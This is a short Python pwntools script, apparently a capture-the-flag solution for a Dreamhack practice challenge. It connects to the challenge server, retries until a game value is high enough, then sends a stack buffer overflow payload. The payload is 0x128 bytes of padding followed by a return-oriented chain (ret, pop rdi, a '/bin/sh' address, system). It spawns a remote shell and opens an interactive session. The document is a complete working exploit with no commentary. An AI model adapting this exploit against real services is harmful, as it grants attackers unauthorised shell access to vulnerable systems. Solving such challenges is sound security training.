from pwn import *

context.arch='amd64'

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 14112
r=remote(HOST,PORT)

system=0x4011a0
binsh=0x40315d
pop_rdi=0x4023c3
ret=0x40101a

while 1:
    r=remote(HOST,PORT)
    try:
        r.sendlineafter(b'[>]', b'1')
        r.sendafter(b'[+] Enter name:', b'Alice')
        r.recvuntil(b'[+] Your number is ')
        n = int(r.recvline().strip().decode()[1])
        if n < 6:
            continue
        payload=flat([
            b'A'*0x128,
            ret,
            pop_rdi,
            binsh,
            system
        ])
        r.sendafter(b'[Alice]', b'A')
        time.sleep(0.08)
        r.sendafter(b'[Alice]', b'A')
        time.sleep(0.08)

        r.sendafter(b'[>]', b'Alice')
        time.sleep(0.08)
        r.sendafter(b'[>]', payload)
        r.recvline()
        r.interactive()

        break
    except EOFError:
        r.close()